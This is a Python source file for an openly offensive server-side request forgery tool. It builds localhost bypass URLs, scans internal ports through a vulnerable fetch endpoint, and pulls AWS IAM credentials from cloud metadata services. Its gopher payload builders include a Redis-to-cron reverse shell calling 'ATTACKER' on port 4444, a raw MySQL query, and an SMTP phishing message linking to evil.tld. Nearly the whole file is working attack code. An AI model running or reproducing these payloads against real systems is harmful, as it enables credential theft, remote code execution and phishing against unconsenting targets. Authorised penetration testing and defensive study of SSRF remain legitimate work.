#!/usr/bin/env python3
"""offensive-ssrf - server-side request forgery operator.

Bypass matrix (decimal, octal, hex, ipv6, dns-rebind), internal port scan through
the SSRF, cloud metadata extraction incl. AWS IMDSv2, and gopher payload builders
(redis RCE, mysql, smtp). Detection by content, banner, length delta and timing.
"""
import argparse
import json
import os
import re
import sys
import time
import urllib.parse

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, net

META = {
    "aws-root": "http://169.254.169.254/latest/meta-data/",
    "aws-creds": "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "aws-userdata": "http://169.254.169.254/latest/user-data",
    "aws-identity": "http://169.254.169.254/latest/dynamic/instance-identity/document",
    "gcp-token": "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
    "azure": "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
    "do": "http://169.254.169.254/metadata/v1.json",
    "aliyun": "http://100.100.100.200/latest/meta-data/",
    "oracle": "http://169.254.169.254/opc/v2/instance/",
}

SIGNS = ["ami-id", "iam/security-credentials", "computeMetadata", "instance-id",
         "AccessKeyId", "SecretAccessKey", "subscriptionId", "serviceAccounts",
         "root:x:0:0", "redis_version", "SSH-2.0", "mysql_native_password"]


def variants(host, port, path="/"):
    return [
        f"http://{host}:{port}{path}",
        f"http://127.0.0.1:{port}{path}",
        f"http://127.1:{port}{path}",
        f"http://2130706433:{port}{path}",
        f"http://0x7f000001:{port}{path}",
        f"http://017700000001:{port}{path}",
        f"http://0177.0.0.1:{port}{path}",
        f"http://[::1]:{port}{path}",
        f"http://[::ffff:127.0.0.1]:{port}{path}",
        f"http://0.0.0.0:{port}{path}",
        f"http://127.0.0.1.nip.io:{port}{path}",
        f"http://{host}:{port}@{host}:{port}{path}",
        f"http://{host}:{port}\\@{host}:{port}{path}",
    ]


def build(url_template, payload):
    """url_template contoh: https://t/fetch?url=FUZZ  atau ?url=1"""
    if "FUZZ" in url_template:
        return url_template.replace("FUZZ", urllib.parse.quote(payload, safe=":/?=&%[]@\\"))
    base, qs = url_template.split("?", 1)
    params = dict(urllib.parse.parse_qsl(qs))
    for k in params:
        params[k] = payload
    return base + "?" + urllib.parse.urlencode(params, safe=":/?=&%[]@")


def probe(tpl, payload, timeout):
    r = net.get(build(tpl, payload), timeout=timeout)
    body = r.text
    hits = [s for s in SIGNS if s.lower() in body.lower()]
    return r, hits


def scan_ports(tpl, host, ports, timeout):
    """Port terbuka = respons beda (isi/banner/panjang) dibanding port tertutup."""
    log.info(f"scan port internal {host}: {len(ports)} port")
    base_payload = f"http://{host}:1/"
    base_r, _ = probe(tpl, base_payload, timeout)
    base_len, base_err = base_r.length, (base_r.error or "")

    def one(p):
        r, hits = probe(tpl, f"http://{host}:{p}/", timeout)
        if hits:
            return p, "banner", ",".join(hits[:2])
        if r.error and r.error != base_err and "refused" not in r.error.lower():
            return p, "error-diff", r.error[:60]
        if abs(r.length - base_len) > 24:
            return p, "len-diff", f"{r.length}b vs {base_len}b"
        if r.elapsed > timeout * 0.7 and not base_r.error:
            return p, "slow", f"{r.elapsed:.2f}s"
        return None

    res = [x for x in net.pmap(one, ports, workers=8) if x]
    for row in res:
        log.ok(f"port {row[0]:<6} {row[1]:<10} {row[2]}")
    return res


def gopher_redis(host, port, command="id"):
    """Redis -> cron RCE lewat gopher. Returns the gopher URL."""
    lines = [
        "*1\r\n$8\r\nflushall\r\n",
        f"*3\r\n$3\r\nset\r\n$1\r\nx\r\n$56\r\n\n*/1 * * * * bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'\n\r\n",
        "*4\r\n$6\r\nconfig\r\n$3\r\nset\r\n$3\r\ndir\r\n$16\r\n/var/spool/cron/\r\n",
        "*4\r\n$6\r\nconfig\r\n$3\r\nset\r\n$10\r\ndbfilename\r\n$4\r\nroot\r\n",
        "*1\r\n$8\r\nsave\r\n",
    ]
    payload = "".join(lines)
    enc = "".join("%{:02x}".format(b) for b in payload.encode())
    return f"gopher://{host}:{port}/_{enc}"


def gopher_mysql(host, port, query="SELECT @@version"):
    """Kirim satu query mentah; butuh kredensial kosong/root tanpa password."""
    payload = bytes([0x00]) + query.encode()
    enc = "".join("%{:02x}".format(b) for b in payload)
    return f"gopher://{host}:{port}/_{enc}"


def gopher_smtp(host, port, to="victim@target.tld", frm="ceo@target.tld"):
    body = (f"EHLO x\r\nMAIL FROM:<{frm}>\r\nRCPT TO:<{to}>\r\nDATA\r\n"
            "Subject: reset\r\n\r\nclick http://evil.tld\r\n.\r\nQUIT\r\n")
    enc = "".join("%{:02x}".format(b) for b in body.encode())
    return f"gopher://{host}:{port}/_{enc}"


def aws_creds_via_ssrf(tpl, timeout):
    """IMDSv1 dulu; kalau kosong, coba IMDSv2 (butuh endpoint yang menerima PUT)."""
    log.info("AWS credential chain")
    r, _ = probe(tpl, META["aws-creds"], timeout)
    role = r.text.strip().splitlines()
    if not role:
        log.warn("role list kosong (IMDSv2 mungkin wajib)")
        return None
    role = role[0].strip()
    log.ok(f"role: {role}")
    r2, _ = probe(tpl, META["aws-creds"] + role, timeout)
    creds = r2.json()
    if creds:
        log.ok("kredensial IAM didapat")
        for k in ("AccessKeyId", "SecretAccessKey", "Token"):
            if creds.get(k):
                log.raw(f"    {k} = {creds[k][:12]}...")
        return creds
    return None


def run(a):
    tpl = a.url
    if "?" not in tpl:
        log.err("URL wajib punya query string: https://t/fetch?url=FUZZ")
        return 1
    log.banner("ssrf")

    if a.gopher:
        if a.gopher == "redis":
            print(gopher_redis(a.rhost, a.rport))
        elif a.gopher == "mysql":
            print(gopher_mysql(a.rhost, a.rport))
        elif a.gopher == "smtp":
            print(gopher_smtp(a.rhost, a.rport))
        return 0

    if a.scan:
        ports = []
        for part in a.scan.split(","):
            if "-" in part:
                lo, hi = part.split("-")
                ports += list(range(int(lo), int(hi) + 1))
            else:
                ports.append(int(part))
        found = scan_ports(tpl, a.rhost, ports, a.timeout)
        if a.evidence and found:
            log.evidence(a.evidence, "ssrf.jsonl", {"target": tpl, "ports": found})
        return 0

    if a.aws:
        c = aws_creds_via_ssrf(tpl, a.timeout)
        if a.evidence and c:
            log.evidence(a.evidence, "ssrf.jsonl", {"target": tpl, "aws": c})
        return 0 if c else 1

    log.info("matriks bypass")
    found = []
    for name, url in META.items():
        r, hits = probe(tpl, url, a.timeout)
        if hits:
            log.ok(f"{name:<12} {r.status} {r.length}b  -> {','.join(hits[:3])}")
            found.append((name, url, r.status, r.length))
    for v in variants(a.rhost, a.rport, a.path):
        r, hits = probe(tpl, v, a.timeout)
        if hits:
            log.ok(f"internal     {v}  -> {','.join(hits[:3])}")
            found.append(("internal", v, r.status, r.length))
        elif r.status and r.length > a.min_len and "refus" not in (r.error or ""):
            log.info(f"interesting  {v}  {r.status} {r.length}b")

    if not found:
        log.warn("nol indikator SSRF; cek blind (kolaborator) atau parameter lain")
    if a.evidence and found:
        log.save(a.evidence, "ssrf.txt",
                 "\n".join("\t".join(map(str, f)) for f in found))
    return 0


def add_args(p):
    p.add_argument("url", help="URL dengan parameter; pakai FUZZ atau ?url=1")
    p.add_argument("--rhost", default="127.0.0.1", help="host internal target")
    p.add_argument("--rport", type=int, default=80)
    p.add_argument("--path", default="/")
    p.add_argument("--scan", default="", help="21,22,80,3306,6379,8080-8090")
    p.add_argument("--aws", action="store_true", help="ambil kredensial IAM")
    p.add_argument("--gopher", default="", choices=["", "redis", "mysql", "smtp"])
    p.add_argument("--min-len", type=int, default=200)
    p.add_argument("--timeout", type=float, default=12)
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_ssrf", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
